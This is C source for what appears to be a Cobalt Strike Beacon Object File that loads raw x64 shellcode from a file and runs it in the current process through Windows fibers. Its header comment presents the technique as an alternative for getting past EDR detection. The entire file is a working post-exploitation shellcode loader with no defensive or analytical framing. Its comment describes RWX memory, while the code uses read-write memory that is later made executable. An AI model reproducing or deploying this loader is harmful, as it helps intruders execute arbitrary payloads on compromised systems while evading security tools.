/*
 * bof-fiber-exec <shellcode-file>
 *
 * Execute raw x64 shellcode in the current process through a fiber.  The
 * payload is copied into RWX memory and run as a fiber; when it returns, the
 * BOF switches back to the original fiber.  Some EDR products still flag
 * RWX + CreateFiber, so this is an alternative primitive rather than a
 * guarantee of stealth.
 *
 * The file must be the raw position-independent code (no PE header).
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"

static LPVOID main_fiber = NULL;
static unsigned char *code_mem = NULL;

static VOID WINAPI fiber_start(LPVOID param)
{
    void (*fn)(void) = (void (*)(void))param;
    fn();
    if (main_fiber) KERNEL32$SwitchToFiber(main_fiber);
}

void go(char *args, int alen)
{
    datap parser;
    char *path;
    int plen = 0;
    unsigned char *data = NULL;
    unsigned int size = 0;
    LPVOID fiber;
    DWORD old = 0;

    BeaconDataParse(&parser, args, alen);
    path = BeaconDataExtract(&parser, &plen);
    if (!path || !path[0]) {
        BeaconPrintf(CALLBACK_ERROR, "usage: fiber-exec <shellcode-file>\n");
        return;
    }

    if (bof_read_file(path, &data, &size) != 0) {
        bof_error_text("shellcode", "cannot read the payload file");
        bof_error_context("path", path);
        return;
    }
    if (size < 16) {
        BeaconPrintf(CALLBACK_ERROR, "payload is too small (%u bytes)\n", size);
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }

    code_mem = (unsigned char *)KERNEL32$VirtualAlloc(NULL, size,
                    MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!code_mem) {
        bof_error_win32("VirtualAlloc", KERNEL32$GetLastError(),
                        "cannot allocate payload memory");
        KERNEL32$VirtualFree(data, 0, MEM_RELEASE);
        return;
    }
    bof_memcpy(code_mem, data, size);
    KERNEL32$VirtualFree(data, 0, MEM_RELEASE);

    if (!KERNEL32$VirtualProtect(code_mem, size, PAGE_EXECUTE_READ,
                                 &old)) {
        bof_error_win32("VirtualProtect", KERNEL32$GetLastError(),
                        "cannot make the payload executable");
        KERNEL32$VirtualFree(code_mem, 0, MEM_RELEASE);
        return;
    }
    KERNEL32$FlushInstructionCache(KERNEL32$GetCurrentProcess(), code_mem, size);

    BeaconPrintf(CALLBACK_OUTPUT, "================ fiber exec ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] payload: %u byte(s) at %p\n", size, code_mem);

    main_fiber = KERNEL32$ConvertThreadToFiber(NULL);
    if (!main_fiber)
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] ConvertThreadToFiber failed (%lu); assuming the "
                     "thread is already a fiber\n",
                     (unsigned long)KERNEL32$GetLastError());

    fiber = KERNEL32$CreateFiber(0, fiber_start, code_mem);
    if (!fiber) {
        bof_error_win32("CreateFiber", KERNEL32$GetLastError(),
                        "cannot create the execution fiber");
        if (main_fiber) KERNEL32$DeleteFiber(main_fiber);
        KERNEL32$VirtualFree(code_mem, 0, MEM_RELEASE);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[+] switching to the payload fiber\n");
    KERNEL32$SwitchToFiber(fiber);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] payload fiber returned\n");

    KERNEL32$DeleteFiber(fiber);
    KERNEL32$VirtualFree(code_mem, 0, MEM_RELEASE);
}
